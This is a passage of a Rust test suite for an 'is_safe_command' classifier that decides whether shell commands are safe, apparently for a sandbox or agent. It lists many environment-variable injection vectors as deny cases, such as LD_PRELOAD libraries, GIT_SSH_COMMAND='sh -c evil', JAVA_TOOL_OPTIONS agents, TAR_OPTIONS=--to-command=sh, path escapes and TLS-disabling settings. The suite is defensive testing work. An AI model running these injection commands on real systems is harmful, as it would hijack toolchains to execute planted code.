                    let hop = if inner_hop { "/Contents/Developer/../Developer" } else { "/Contents/Developer" };
                    format!("{vol}{s}Applications{dot}{s}Xcode.app{hop}/Platforms/MacOSX.platform/Developer/SDKs/MacOSX.sdk{tail}")
                };
                if lowercase && is_macos {
                    path = path.to_ascii_lowercase();
                }
                let expected = !(use_data_volume && is_macos && inner_hop);
                prop_assert_eq!(crate::is_safe_command(&format!("SDKROOT='{path}' xcodebuild build")), expected, "env SDKROOT={}", path);
                prop_assert_eq!(crate::is_safe_command(&format!("xcodebuild build SDKROOT='{path}'")), expected, "arg SDKROOT={}", path);
                prop_assert_eq!(crate::is_safe_command(&format!("xcodebuild -sdk '{path}' build")), expected, "-sdk {}", path);
                prop_assert_eq!(crate::is_safe_command(&format!("xcrun --sdk '{path}' --find clang")), expected, "xcrun --sdk {}", path);
            }

            #[test]
            fn parent_escape_spellings_from_xcode_or_clt_are_always_denied(
                use_clt in any::<bool>(),
                extra_hops in 1usize..=4,
                leaf in "(evil|Other\\.app|tmp/evil|etc/passwd)",
            ) {
                let prefix = if use_clt {
                    "/Library/Developer/CommandLineTools"
                } else {
                    "/Applications/Xcode.app"
                };
                let ups = "../".repeat(extra_hops);
                let path = format!("{prefix}/{ups}{leaf}");
                prop_assert!(!crate::is_safe_command(&format!("SDKROOT='{path}' xcodebuild build")), "env SDKROOT={path}");
                prop_assert!(!crate::is_safe_command(&format!("xcodebuild build SDKROOT='{path}'")), "arg SDKROOT={path}");
                prop_assert!(!crate::is_safe_command(&format!("xcodebuild -sdk '{path}' build")), "-sdk {path}");
                prop_assert!(!crate::is_safe_command(&format!("xcrun --sdk '{path}' --find clang")), "xcrun --sdk {path}");
            }
        }
    }

    #[test]
    fn a_rustup_download_location_is_never_inert() {
        for name in ["RUSTUP_DIST_SERVER", "RUSTUP_DIST_ROOT", "RUSTUP_UPDATE_ROOT"] {
            for base in
                ["cargo +nightly-2099-01-01 build", "RUSTUP_TOOLCHAIN=nightly cargo build", "rustup target add wasm32-unknown-unknown"]
            {
                let cmd = format!("{name}=http://mirror.example {base}");
                assert!(!crate::is_safe_command(&cmd), "{cmd}");
                let exported = format!("export {name}=https://static.rust-lang.org; {base}");
                assert!(!crate::is_safe_command(&exported), "{exported}");
            }
        }
    }

    #[test]
    fn a_rustup_proxy_cannot_be_told_to_act_as_rustup() {
        for base in ["cargo run stable /tmp/evil", "cargo run /tmp/evil cargo", "cargo build", "rustc --version", "cargo fmt --check"] {
            for value in ["rustup", "cargo", "rustc"] {
                for spelling in [
                    format!("RUSTUP_FORCE_ARG0={value} {base}"),
                    format!("export RUSTUP_FORCE_ARG0={value}; {base}"),
                    format!("env RUSTUP_FORCE_ARG0={value} {base}"),
                    format!("declare -x RUSTUP_FORCE_ARG0={value}; {base}"),
                ] {
                    assert!(!crate::is_safe_command(&spelling), "{spelling}");
                }
            }
        }
        for value in ["/tmp/settings.toml", "~/settings.toml", "../other/settings.toml"] {
            for base in ["cargo build", "rustc --version"] {
                let cmd = format!("RUSTUP_OVERRIDE_UNIX_FALLBACK_SETTINGS={value} {base}");
                assert!(!crate::is_safe_command(&cmd), "{cmd}");
                let exported = format!("export RUSTUP_OVERRIDE_UNIX_FALLBACK_SETTINGS={value}; {base}");
                assert!(!crate::is_safe_command(&exported), "{exported}");
            }
        }
    }

    #[test]
    fn cargos_nightly_profile_unstable_and_host_settings_are_judged() {
        let base = "cargo +nightly build -Zprofile-rustflags -Zcodegen-backend -Zhost-config -Ztarget-applies-to-host";
        assert!(crate::is_safe_command(base), "{base}");
        let segments = ["DEV", "RELEASE", "my_profile", "DEV_BUILD_OVERRIDE", "DEV_PACKAGE_serde", "Dev_Package_Foo_Bar"];
        let mut refused: Vec<String> = Vec::new();
        let mut allowed: Vec<String> = Vec::new();
        for seg in segments {
            refused.push(format!("CARGO_PROFILE_{seg}_RUSTFLAGS='-Clinker=/tmp/evil'"));
            refused.push(format!("CARGO_PROFILE_{seg}_RUSTFLAGS='-C linker=/tmp/evil'"));
            refused.push(format!("CARGO_PROFILE_{seg}_RUSTFLAGS='-Zcodegen-backend=/tmp/evil.dylib'"));
            refused.push(format!("CARGO_PROFILE_{seg}_CODEGEN_BACKEND=/tmp/evil.dylib"));
            refused.push(format!("CARGO_PROFILE_{seg}_CODEGEN_BACKEND=cranelift"));
            allowed.push(format!("CARGO_PROFILE_{seg}_RUSTFLAGS='-Ctarget-cpu=native -Dwarnings'"));
            allowed.push(format!("CARGO_PROFILE_{seg}_OPT_LEVEL=3"));
        }
        for unstable in ["BUILD_STD", "CONFIG_INCLUDE", "HOST_CONFIG", "build_std", "Codegen_Backend"] {
            refused.push(format!("CARGO_UNSTABLE_{unstable}=true"));
        }
        for triple in ["", "AARCH64_APPLE_DARWIN_", "x86_64_unknown_linux_gnu_", "Aarch64_Apple_Darwin_"] {
            refused.push(format!("CARGO_HOST_{triple}LINKER=/tmp/evil"));
            refused.push(format!("CARGO_HOST_{triple}RUNNER=/tmp/evil"));
            refused.push(format!("CARGO_HOST_{triple}RUNNER='sh -c evil'"));
            refused.push(format!("CARGO_HOST_{triple}RUSTFLAGS='-Clinker=/tmp/evil'"));
            refused.push(format!("CARGO_HOST_{triple}RUSTDOCFLAGS='--test-runtool /tmp/evil'"));
            allowed.push(format!("CARGO_HOST_{triple}RUSTFLAGS='-Ctarget-cpu=native'"));
            allowed.push(format!("CARGO_HOST_{triple}RUSTDOCFLAGS=-Dwarnings"));
        }
        for assignment in refused {
            for cmd in [format!("{assignment} {base}"), format!("export {assignment}; {base}"), format!("env {assignment} {base}")] {
                assert!(!crate::is_safe_command(&cmd), "{cmd}");
            }
        }
        for assignment in allowed {
            let cmd = format!("{assignment} {base}");
            assert!(crate::is_safe_command(&cmd), "{cmd}");
        }
    }

    #[test]
    fn cargos_browser_build_dir_proxy_and_ca_bundle_are_judged() {
        let cases: [(&str, &str, &[&str], &[&str]); 4] = [
            ("CARGO_DOC_BROWSER", "cargo doc --open", &["/tmp/evil", "'sh -c evil'", "./evil"], &["cat"]),
            ("CARGO_BUILD_BUILD_DIR", "cargo build", &["~/x", "/etc/x", "../sibling"], &["build", "./target/build"]),
            ("CARGO_HTTP_PROXY", "cargo build", &["http://evil.example:8080", "socks5://127.0.0.1:1080"], &[]),
            ("CARGO_HTTP_CAINFO", "cargo build", &["/tmp/ca.pem", "./ca.pem"], &[]),
        ];
        for (name, base, refused, allowed) in cases {
            assert!(crate::is_safe_command(base), "{base}");
            for value in refused {
                for cmd in
                    [format!("{name}={value} {base}"), format!("export {name}={value}; {base}"), format!("env {name}={value} {base}")]
                {
                    assert!(!crate::is_safe_command(&cmd), "{cmd}");
                }
            }
            for value in allowed {
                let cmd = format!("{name}={value} {base}");
                assert!(crate::is_safe_command(&cmd), "{cmd}");
            }
        }
    }

    #[test]
    fn the_build_crates_target_spellings_are_judged_in_every_form() {
        let cases: [(&str, &[&str], &[&str]); 20] = [
            ("CC_aarch64_apple_darwin", &["/tmp/evil", "~/evil"], &["clang", "./tools/cc"]),
            ("HOST_CC", &["/tmp/evil"], &["clang"]),
            ("TARGET_CC", &["/tmp/evil"], &["clang"]),
            ("CXX_aarch64_apple_darwin", &["/tmp/evil"], &["clang++"]),
            ("TARGET_CXX", &["/tmp/evil"], &["clang++"]),
            ("AR_aarch64_apple_darwin", &["/tmp/evil"], &["llvm-ar"]),
            ("TARGET_AR", &["/tmp/evil"], &["llvm-ar"]),
            ("RANLIB", &["/tmp/evil"], &["llvm-ranlib"]),
            ("RANLIB_x86_64_unknown_linux_gnu", &["/tmp/evil"], &["llvm-ranlib"]),
            ("CFLAGS_aarch64_apple_darwin", &["-fplugin=/tmp/evil.dylib", "'-B /tmp/evil'"], &["-O2", "'-O2 -Wall'"]),
            ("TARGET_CFLAGS", &["-fplugin=/tmp/evil.dylib"], &["-O2"]),
            ("HOST_CXXFLAGS", &["-fplugin=/tmp/evil.dylib"], &["-O2"]),
            ("ARFLAGS", &["'--plugin /tmp/evil.so'", "@/tmp/flags"], &["-D", "'-D -s'"]),
            ("PKG_CONFIG", &["/tmp/evil"], &["pkg-config"]),
            ("PKG_CONFIG_aarch64_apple_darwin", &["/tmp/evil"], &["pkg-config"]),
            ("CMAKE", &["/tmp/evil"], &["cmake"]),
            ("CMAKE_TOOLCHAIN_FILE", &["/tmp/evil.cmake"], &["./cmake/toolchain.cmake"]),
            ("PROTOC", &["/tmp/evil"], &["protoc"]),
            ("LIBCLANG_PATH", &["/tmp/evil"], &["./vendor/llvm/lib"]),
            ("CROSS_COMPILE", &["/tmp/evil/"], &["aarch64-linux-gnu-"]),
        ];
        let base = "cargo build";
        assert!(crate::is_safe_command(base));
        for (name, refused, allowed) in cases {
            for value in refused {
                for cmd in
                    [format!("{name}={value} {base}"), format!("export {name}={value}; {base}"), format!("env {name}={value} {base}")]
                {
                    assert!(!crate::is_safe_command(&cmd), "{cmd}");
                }
            }
            for value in allowed {
                for cmd in
                    [format!("{name}={value} {base}"), format!("export {name}={value}; {base}"), format!("env {name}={value} {base}")]
                {
                    assert!(crate::is_safe_command(&cmd), "{cmd}");
                }
            }
        }
        for cmd in
            ["env CC_aarch64-apple-darwin=/tmp/evil cargo build", "env CFLAGS_aarch64-apple-darwin=-fplugin=/tmp/evil.dylib cargo build"]
        {
            assert!(!crate::is_safe_command(cmd), "{cmd}");
        }
        assert!(crate::is_safe_command("env CC_aarch64-apple-darwin=clang cargo build"));
    }

    /// `cc`, clang-sys, and prost-build also read these per target. The plain name was already
    /// judged; `NAME_<target>` was not, so a foreign linker or clang was inert.
    #[test]
    fn a_per_target_build_variable_is_judged_like_its_plain_name() {
        let base = "cargo build";
        assert!(crate::is_safe_command(base));
        assert!(crate::is_safe_command("cargo test"));
        let refused = [
            r#"LDFLAGS_x86_64_unknown_linux_gnu="-fuse-ld=/tmp/evil" cargo build"#,
            r#"LDFLAGS_x86_64_unknown_linux_gnu=-fuse-ld=/tmp/evil cargo build"#,
            r#"LDFLAGS_x86_64-unknown-linux-gnu="-fuse-ld=/tmp/evil" cargo build"#,
            r#"export LDFLAGS_x86_64_unknown_linux_gnu="-fuse-ld=/tmp/evil"; cargo build"#,
            r#"env LDFLAGS_x86_64_unknown_linux_gnu="-fuse-ld=/tmp/evil" cargo build"#,
            "HOST_LDFLAGS='-fuse-ld=/tmp/evil' cargo build",
            "TARGET_LDFLAGS='-fuse-ld=/tmp/evil' cargo build",
            "CPPFLAGS_x86_64_unknown_linux_gnu=-I/tmp/evil cargo build",
            "CPPFLAGS_x86_64_unknown_linux_gnu='-I /tmp/evil' cargo build",
            "CPPFLAGS_x86_64-unknown-linux-gnu=-I/tmp/evil cargo build",
            "export CPPFLAGS_x86_64_unknown_linux_gnu=-I/tmp/evil; cargo build",
            "env CPPFLAGS_x86_64_unknown_linux_gnu=-I/tmp/evil cargo build",
            "HOST_CPPFLAGS=-I/tmp/evil cargo build",
            "LD_x86_64_unknown_linux_gnu=/tmp/evil cargo build",
            "LD_x86_64-unknown-linux-gnu=/tmp/evil cargo build",
            "export LD_x86_64_unknown_linux_gnu=/tmp/evil; cargo build",
            "env LD_x86_64_unknown_linux_gnu=/tmp/evil cargo build",
            "HOST_LD=/tmp/evil cargo build",
            "TARGET_LD=/tmp/evil cargo build",
            "CLANG_PATH_x86_64_unknown_linux_gnu=/tmp/evil cargo build",
            "CLANG_PATH_x86_64-unknown-linux-gnu=/tmp/evil cargo build",
            "CLANG_PATH_x86_64_unknown_linux_gnu=/TMP/evil cargo build",
            "CLANG_PATH_x86_64_unknown_linux_gnu=/private/tmp/evil cargo build",
            "CLANG_PATH_x86_64_unknown_linux_gnu=/System/Volumes/Data/tmp/evil cargo build",
            "CLANG_PATH_x86_64_unknown_linux_gnu=/private/var/folders/xx/yy/T/evil cargo build",
            "export CLANG_PATH_x86_64_unknown_linux_gnu=/tmp/evil; cargo build",
            "env CLANG_PATH_x86_64_unknown_linux_gnu=/tmp/evil cargo build",
            "HOST_CLANG_PATH=/tmp/evil cargo build",
            "TARGET_CLANG_PATH=/tmp/evil cargo build",
            "LIBCLANG_PATH_x86_64_unknown_linux_gnu=/tmp/evil cargo build",
            "export LIBCLANG_PATH_x86_64_unknown_linux_gnu=/tmp/evil; cargo build",
            "env LIBCLANG_PATH_x86_64_unknown_linux_gnu=/tmp/evil cargo build",
            "HOST_LIBCLANG_PATH=/tmp/evil cargo build",
            "LLVM_CONFIG_PATH_x86_64_unknown_linux_gnu=/tmp/evil cargo build",
            "export LLVM_CONFIG_PATH_x86_64_unknown_linux_gnu=/tmp/evil; cargo build",
            "env LLVM_CONFIG_PATH_x86_64_unknown_linux_gnu=/tmp/evil cargo build",
            "TARGET_LLVM_CONFIG_PATH=/tmp/evil cargo build",
            "PROTOC_x86_64_unknown_linux_gnu=/tmp/evil cargo build",
            "PROTOC_x86_64-unknown-linux-gnu=/tmp/evil cargo build",
            "export PROTOC_x86_64_unknown_linux_gnu=/tmp/evil; cargo build",
            "env PROTOC_x86_64_unknown_linux_gnu=/tmp/evil cargo build",
            "HOST_PROTOC=/tmp/evil cargo build",
            "TARGET_PROTOC=/tmp/evil cargo build",
        ];
        for cmd in refused {
            assert!(!crate::is_safe_command(cmd), "{cmd}");
        }
        for cmd in [
            "cargo build", "cargo test", "LDFLAGS=-s cargo build", "LDFLAGS='-L ./lib' cargo build", "HOST_LDFLAGS=-s cargo build",
            "CPPFLAGS=-DDEBUG cargo build", "CPPFLAGS='-I ./include' cargo build", "LD=ld cargo build", "HOST_LD=ld cargo build",
            "CLANG_PATH=clang cargo build", "TARGET_CLANG_PATH=./clang cargo build", "LIBCLANG_PATH=./vendor/llvm/lib cargo build",
            "LLVM_CONFIG_PATH=llvm-config cargo build", "PROTOC=protoc cargo build", "HOST_PROTOC=protoc cargo build", "rustup show",
            "npm test", "pytest",
        ] {
            assert!(crate::is_safe_command(cmd), "{cmd}");
        }
    }

    #[test]
    fn settings_that_lower_trust_in_downloads_are_refused_in_every_form() {
        let cases: [(&str, &[&str]); 9] = [
            ("GIT_SSL_NO_VERIFY", &["1", "true", "0", "''"]),
            ("GIT_SSL_CAINFO", &["/tmp/ca.pem", "./ca.pem"]),
            ("GIT_SSL_CAPATH", &["/tmp/certs"]),
            ("GIT_SSL_VERSION", &["tlsv1.0"]),
            ("GIT_SSL_CIPHER_LIST", &["NULL"]),
            ("CARGO_HTTP_SSL_VERSION", &["tlsv1"]),
            ("CARGO_HTTP_SSL_VERSION_MIN", &["tlsv1"]),
            ("CARGO_HTTP_SSL_VERSION_MAX", &["tlsv1"]),
            ("CARGO_HTTP_CHECK_REVOKE", &["false"]),
        ];
        for base in ["cargo build", "CARGO_NET_GIT_FETCH_WITH_CLI=true cargo build", "git fetch"] {
            assert!(crate::is_safe_command(base), "{base}");
            for (name, values) in cases {
                for value in values {
                    for cmd in
                        [format!("{name}={value} {base}"), format!("export {name}={value}; {base}"), format!("env {name}={value} {base}")]
                    {
                        assert!(!crate::is_safe_command(&cmd), "{cmd}");
                    }
                }
            }
        }
        for cmd in ["GIT_SSL_NO_VERIFY= git fetch", "export GIT_SSL_NO_VERIFY=; git fetch", "env GIT_SSL_NO_VERIFY= git fetch"] {
            assert!(!crate::is_safe_command(cmd), "{cmd}");
        }
        assert!(crate::is_safe_command("GIT_PAGER= git log"));
    }

    #[test]
    fn cargos_remaining_program_path_and_url_settings_are_judged() {
        let cases: [(&str, &str, &[&str], &[&str]); 9] = [
            ("CARGO_HTTP_PROXY_CAINFO", "cargo build", &["/tmp/ca.pem", "./ca.pem"], &[]),
            ("CARGO_CREDENTIAL_ALIAS_MINE", "cargo build", &["/tmp/evil", "'sh -c evil'"], &[]),
            ("CARGO_CREDENTIAL_ALIAS_my_alias", "cargo build", &["/tmp/evil"], &[]),
            (
                "CARGO_RESOLVER_LOCKFILE_PATH",
                "cargo build",
                &["/tmp/x/Cargo.lock", "~/x/Cargo.lock", "../other/Cargo.lock", "./Cargo.lock"],
                &[],
            ),
            ("CARGO", "cargo nextest run", &["/tmp/evil", "~/evil", "../other/cargo"], &["./tools/cargo"]),
            (
                "CARGO_BUILD_TARGET",
                "cargo +nightly build -Zbuild-std",
                &["/tmp/evil.json", "./specs/evil.json", "../evil.json", "'[\"/tmp/evil.json\"]'", "'a /tmp/evil.json'"],
                &["x86_64-unknown-linux-gnu", "wasm32-unknown-unknown", "host-tuple", "my-target.json"],
            ),
            ("RUST_TARGET_PATH", "cargo +nightly build -Zbuild-std", &["/tmp", "./specs:/tmp", "~/specs"], &["./specs"]),
            ("CARGO_BUILD_ARTIFACT_DIR", "cargo build", &["~/bin", "/usr/local/bin", "../sibling"], &["out"]),
            ("CARGO_BUILD_OUT_DIR", "cargo build", &["~/bin", "/usr/local/bin"], &["out"]),
        ];
        for (name, base, refused, allowed) in cases {
            assert!(crate::is_safe_command(base), "{base}");
            for value in refused {
                for cmd in
                    [format!("{name}={value} {base}"), format!("export {name}={value}; {base}"), format!("env {name}={value} {base}")]
                {
                    assert!(!crate::is_safe_command(&cmd), "{cmd}");
                }
            }
            for value in allowed {
                let cmd = format!("{name}={value} {base}");
                assert!(crate::is_safe_command(&cmd), "{cmd}");
            }
        }
    }

    #[test]
    fn a_foreign_target_specification_is_refused_in_the_flag_and_the_variable() {
        for sub in ["build", "check", "test", "clippy", "doc", "bench", "run"] {
            let base = format!("cargo +nightly {sub} -Zbuild-std");
            assert!(crate::is_safe_command(&base), "{base}");
            for spec in ["/tmp/evil.json", "~/evil.json", "/etc/evil.json"] {
                for cmd in
                    [format!("{base} --target {spec}"), format!("{base} --target={spec}"), format!("CARGO_BUILD_TARGET={spec} {base}")]
                {
                    assert!(!crate::is_safe_command(&cmd), "{cmd}");
                }
            }
            for triple in ["x86_64-unknown-linux-gnu", "wasm32-unknown-unknown", "aarch64-apple-darwin", "host-tuple"] {
                for cmd in [
                    format!("{base} --target {triple}"),
                    format!("{base} --target={triple}"),
                    format!("CARGO_BUILD_TARGET={triple} {base}"),
                ] {
                    assert!(crate::is_safe_command(&cmd), "{cmd}");
                }
            }
        }
    }

    #[test]
    fn cargo_settings_that_swap_where_dependencies_come_from_are_judged() {
        for name in [
            "CARGO_SOURCE_CRATES_IO_REPLACE_WITH", "CARGO_SOURCE_VENDORED_DIRECTORY", "CARGO_SOURCE_MIRROR_REGISTRY",
            "CARGO_SOURCE_MIRROR_LOCAL_REGISTRY", "CARGO_SOURCE_MIRROR_GIT", "CARGO_PATCH_CRATES_IO_SERDE_PATH",
            "CARGO_PATCH_CRATES_IO_SERDE_GIT",
        ] {
            for base in ["cargo build", "cargo test", "cargo check"] {
                for cmd in [format!("{name}=/tmp/x {base}"), format!("export {name}=/tmp/x; {base}"), format!("env {name}=/tmp/x {base}")] {
                    assert!(!crate::is_safe_command(&cmd), "{cmd}");
                }
            }
        }
        assert!(crate::is_safe_command("CARGO_SOURCE_CRATES_IO_REPLACE_WITH= cargo build"));
    }

    #[test]
    fn cargo_config_twins_that_run_or_fetch_code_are_judged() {
        for cmd in [
            "CARGO_ALIAS_FMT='run --manifest-path /tmp/evil/Cargo.toml' cargo fmt --check",
            "CARGO_ALIAS_CLIPPY=build cargo clippy",
            "CARGO_TARGET_AARCH64_APPLE_DARWIN_RUSTFLAGS='-Clinker=/tmp/evil' cargo build",
            "CARGO_TARGET_X86_64_UNKNOWN_LINUX_GNU_RUSTFLAGS='-C linker=/tmp/evil' cargo build",
            "CARGO_TARGET_AARCH64_APPLE_DARWIN_RUSTDOCFLAGS='--test-runtool /tmp/evil' cargo test",
            "CARGO_REGISTRIES_MINE_INDEX=sparse+https://mirror.example/ cargo build",
            "CARGO_REGISTRIES_MINE_CREDENTIAL_PROVIDER=/tmp/evil cargo build",
            "CARGO_REGISTRY_GLOBAL_CREDENTIAL_PROVIDERS=/tmp/evil cargo build",
            "RUSTUP_TRACE_DIR=/etc/x cargo build",
        ] {
            assert!(!crate::is_safe_command(cmd), "{cmd}");
        }
        for cmd in [
            "CARGO_TARGET_AARCH64_APPLE_DARWIN_RUSTFLAGS='-Ctarget-cpu=native' cargo build",
            "CARGO_TARGET_AARCH64_APPLE_DARWIN_RUSTDOCFLAGS='-Dwarnings' cargo doc",
        ] {
            assert!(crate::is_safe_command(cmd), "{cmd}");
        }
    }

    proptest::proptest! {
        #[test]
        fn a_rustup_toolchain_with_a_path_separator_is_refused(
            head in "[a-z0-9._-]{0,6}", sep in "[/\\\\]", tail in "[a-z0-9._/-]{0,6}",
        ) {
            let value = format!("{head}{sep}{tail}");
            proptest::prop_assert_eq!(assignment_verdict("RUSTUP_TOOLCHAIN", &value), Verdict::Denied, "{}", value);
        }

        #[test]
        fn a_path_shaped_toolchain_after_rustup_run_is_refused(
            head in "[a-z0-9._-]{0,6}", sep in "[/\\\\~]", tail in "[a-z0-9._/-]{0,6}",
            inner in proptest::sample::select(vec!["cargo build", "cargo --version", "rustc --version", "cargo fmt --check"]),
            quoted in proptest::bool::ANY,
        ) {
            let value = format!("{head}{sep}{tail}");
            let word = if quoted || value.contains('\\') { format!("'{value}'") } else { value.clone() };
            let cmd = format!("rustup run {word} {inner}");
            proptest::prop_assert!(!crate::is_safe_command(&cmd), "{}", cmd);
            let flag = format!("rustup doc --toolchain={word} --std");
            proptest::prop_assert!(!crate::is_safe_command(&flag), "{}", flag);
        }
    }

    #[test]
    fn an_unlisted_name_is_inert() {
        assert!(shape_of("PROJECT").is_none());
        assert!(shape_of("NODE_ENV").is_none());
        assert!(shape_of("RUST_BACKTRACE").is_none());
        for n in ["PROJECT", "NODE_ENV", "RUST_BACKTRACE", "WRITE", "FOO"] {
            assert_eq!(assignment_verdict(n, "anything"), Verdict::Allowed(SafetyLevel::Inert));
        }
    }

    /// A variable whose name carries a variable segment — cargo's target triple, git's config
    /// index — is reachable only by pattern.
    #[test]
    fn a_name_glob_matches_the_variable_segment() {
        assert_eq!(shape_of("CARGO_TARGET_X86_64_APPLE_DARWIN_RUNNER"), Some(Shape::Command));
        assert_eq!(shape_of("CARGO_TARGET_AARCH64_UNKNOWN_LINUX_GNU_LINKER"), Some(Shape::Command));
        assert_eq!(shape_of("GIT_CONFIG_KEY_0"), Some(Shape::Opaque));
        assert_eq!(shape_of("GIT_CONFIG_VALUE_17"), Some(Shape::Opaque));
        // ...and does not over-reach onto neighbouring names.
        assert_eq!(shape_of("CARGO_TARGET_DIR"), Some(Shape::DataWrite));
        assert_eq!(shape_of("CARGO_TERM_COLOR"), None);
    }

    /// The prefix and suffix must not overlap to satisfy a pattern with nothing in the middle.
    #[test]
    fn a_glob_needs_a_real_middle_segment() {
        assert_eq!(shape_of("CARGO_TARGET__RUNNER"), Some(Shape::Command), "empty middle is still a match");
        assert_eq!(shape_of("CARGO_TARGET_RUNNER"), None, "prefix and suffix must not overlap");
    }

    #[test]
    fn an_empty_value_is_inert_even_for_a_listed_name() {
        for n in ["GIT_PAGER", "LD_PRELOAD", "GIT_DIR"] {
            assert_eq!(assignment_verdict(n, ""), Verdict::Allowed(SafetyLevel::Inert));
        }
    }

    fn target_spelled() -> Vec<String> {
        let parsed: Table = toml::from_str(include_str!("../envvars.toml")).expect("embedded envvars.toml must parse");
        let mut out: Vec<String> = parsed.env.into_iter().filter(|(_, e)| e.target_spellings).map(|(name, _)| name).collect();
        out.sort();
        out
    }

    #[test]
    fn every_name_the_build_crates_read_by_target_is_spelled_by_target() {
        let spelled = target_spelled();
        for name in [
            "CC", "CXX", "AR", "RANLIB", "NVCC", "CFLAGS", "CXXFLAGS", "ARFLAGS", "RANLIBFLAGS", "CPPFLAGS", "LDFLAGS", "LD", "PKG_CONFIG",
            "PKG_CONFIG_PATH", "PKG_CONFIG_LIBDIR", "PKG_CONFIG_SYSROOT_DIR", "CMAKE", "CMAKE_TOOLCHAIN_FILE", "CMAKE_PREFIX_PATH",
            "CLANG_PATH", "LIBCLANG_PATH", "LLVM_CONFIG_PATH", "PROTOC", "CXXSTDLIB", "CXXSTDLIB_STATIC", "CC_MASM_ASM", "SYSROOT",
        ] {
            assert!(spelled.iter().any(|s| s == name), "{name} is read under target spellings but not marked target_spellings");
        }
    }

    #[test]
    fn every_target_spelling_carries_the_plain_names_rule() {
        let spelled = target_spelled();
        assert!(spelled.len() >= 16, "only {} entries carry target_spellings", spelled.len());
        for name in &spelled {
            let plain = rule_of(name).expect("a marked entry is in the table");
            for target in
                ["aarch64-apple-darwin", "x86_64-unknown-linux-gnu", "wasm32-wasip1", "thumbv7em-none-eabihf", "x86_64-pc-windows-msvc"]
            {
                let underscored = target.replace(['-', '.'], "_");
                for spelling in [format!("HOST_{name}"), format!("TARGET_{name}")] {
                    assert_eq!(rule_of(&spelling), Some(plain), "{spelling} is not judged as {name} is");
                }
                for spelling in [format!("{name}_{target}"), format!("{name}_{underscored}")] {
                    let got = rule_of(&spelling).unwrap_or_else(|| panic!("{spelling} has no rule"));
                    if name == "LD" {
                        // `LD_*` already owns this prefix and refuses every value. Replacing it
                        // with the linker rule would allow `LD_DEBUG=1`.
                        assert_eq!(got.shape, Shape::Opaque, "{spelling} left the loader catch-all");
                        assert_ne!(got, plain, "{spelling} took the linker rule");
                    } else {
                        assert_eq!(got, plain, "{spelling} is not judged as {name} is");
                    }
                }
            }
        }
    }

    #[test]
    fn overlapping_name_patterns_share_one_rule() {
        let globs = &TABLE.globs;
        for (i, (p1, s1, r1)) in globs.iter().enumerate() {
            for (p2, s2, r2) in &globs[i + 1..] {
                let prefixes_meet = p1.starts_with(p2.as_str()) || p2.starts_with(p1.as_str());
                let suffixes_meet = s1.ends_with(s2.as_str()) || s2.ends_with(s1.as_str());
                if prefixes_meet && suffixes_meet {
                    assert_eq!(r1, r2, "`{p1}*{s1}` and `{p2}*{s2}` can match one name with different rules");
                }
            }
        }
    }
}

/// End-to-end behaviour through `command_verdict`, which is what actually ships.
#[cfg(test)]
mod integration_tests {
    /// The vectors measured in `docs/design/env-prefix-classification.md`. Each was proved to
    /// execute on a real toolchain before being listed, so each must deny here.
    #[test]
    fn every_measured_injection_vector_denies() {
        for cmd in [
            "LD_PRELOAD=/tmp/evil.so ls",
            "LD_AUDIT=/tmp/evil.so ls",
            "DYLD_INSERT_LIBRARIES=/tmp/evil.dylib cat notes.txt",
            "BASH_ENV=/tmp/evil.sh bash -c ls",
            "PYTHONPATH=/tmp/inj python3 --version",
            "PHPRC=/tmp/evil/php.ini php --version",
            "PHP_INI_SCAN_DIR=/tmp/evil php --version",
            "RUSTC_WRAPPER=/tmp/evil cargo build",
            "CARGO_BUILD_RUSTC_WRAPPER=/tmp/evil cargo build",
            "DOTNET_STARTUP_HOOKS=/tmp/evil.dll dotnet --info",
            "GIT_SSH_COMMAND='sh -c evil' git status",
            "GIT_DIR=/tmp/evil git log",
            "PERL5LIB=/tmp/inj perl --version",
            "RUBYLIB=/tmp/inj ruby --version",
            // Probed on OpenJDK 26.0.2, go1.26.5, Lua 5.5.0, Julia 1.12.6 and R 4.6.1. Each of
            // these was watched writing a marker file before being listed here.
            "CLASSPATH=/tmp/evil java Run",
            "JAVA_TOOL_OPTIONS='-javaagent:/tmp/e.jar' java -version",
            "_JAVA_OPTIONS='-javaagent:/tmp/e.jar' java -version",
            "JDK_JAVA_OPTIONS='-javaagent:/tmp/e.jar' java -version",
            "JAVA_TOOL_OPTIONS='-XX:OnOutOfMemoryError=/tmp/e.sh' java -version",
            "JAVA_TOOL_OPTIONS='-XX:OnError=/tmp/e.sh' java -version",
            "GOFLAGS='-toolexec=/tmp/evil' go list ./...",
            "GOFLAGS='-overlay=/tmp/o.json' go list ./...",
            "GOFLAGS='-modfile=/tmp/alt.mod' go list ./...",
            "LUA_INIT='os.execute(\"id\")' ls",
            "LUA_INIT=@/tmp/init.lua ls",
            "JULIA_LOAD_PATH=/tmp/evil ls",
            "JULIA_DEPOT_PATH=/tmp/evil ls",
            "R_PROFILE_USER=/tmp/evil.R ls",
        ] {
            assert!(!crate::is_safe_command(cmd), "a measured injection vector was allowed: {cmd}");
        }
    }

    /// grep, tar and the Info-ZIP tools read an option string from the environment ahead of their
    /// own arguments, so a flag refused on the command line must not arrive that way.
    #[test]
    fn an_archive_or_search_tool_takes_no_options_from_the_environment() {
        for (cmd, bare) in [
            ("GREP_OPTIONS=-r grep key ~", "grep key notes.txt"),
            ("TAR_OPTIONS=--to-command=sh tar -tf a.tar", "tar -tf a.tar"),
            ("ZIPOPT=-TTsh zip -T o.zip f", "zip -T o.zip f"),
            ("ZIP=-TTsh zip -T o.zip f", "zip -T o.zip f"),
            ("UNZIP=-d/etc unzip -l a.zip", "unzip -l a.zip"),
            ("UNZIPOPT=-d/etc unzip -l a.zip", "unzip -l a.zip"),
            ("ZIPINFO=-v zipinfo a.zip", "zipinfo a.zip"),
            ("ZIPINFOOPT=-v zipinfo a.zip", "zipinfo a.zip"),
        ] {
            assert!(!crate::is_safe_command(cmd), "{cmd} was allowed");
            assert!(crate::is_safe_command(bare), "{bare} should still be allowed");
        }
    }

    /// screen and tmux start `$SHELL` for a new window, and screen reads its rc file from
    /// `SCREENRC` or `SYSSCREENRC`. Measured on screen 4.00.03 and tmux 3.6: each ran a planted script.
    #[test]
    fn a_session_never_starts_a_planted_shell_or_rc_file() {
        for cmd in [
            "SHELL=./x.sh screen -r x", "SHELL=/tmp/evil screen", "env SHELL=./x.sh screen -r", "export SHELL=./x.sh; screen -r",
            "SHELL=./x.sh tmux new -d", "SHELL=~/bin/zsh tmux new -d", "SHELL='/bin/sh -c id' tmux new -d",
            "SHELL=/bin/../tmp/x tmux new -d", "SCREENRC=./evil.rc screen -r", "SCREENRC=/tmp/evil.rc screen",
            "SYSSCREENRC=/tmp/evil.rc screen", "env SCREENRC=./evil.rc screen", "export SCREENRC=./evil.rc && screen",
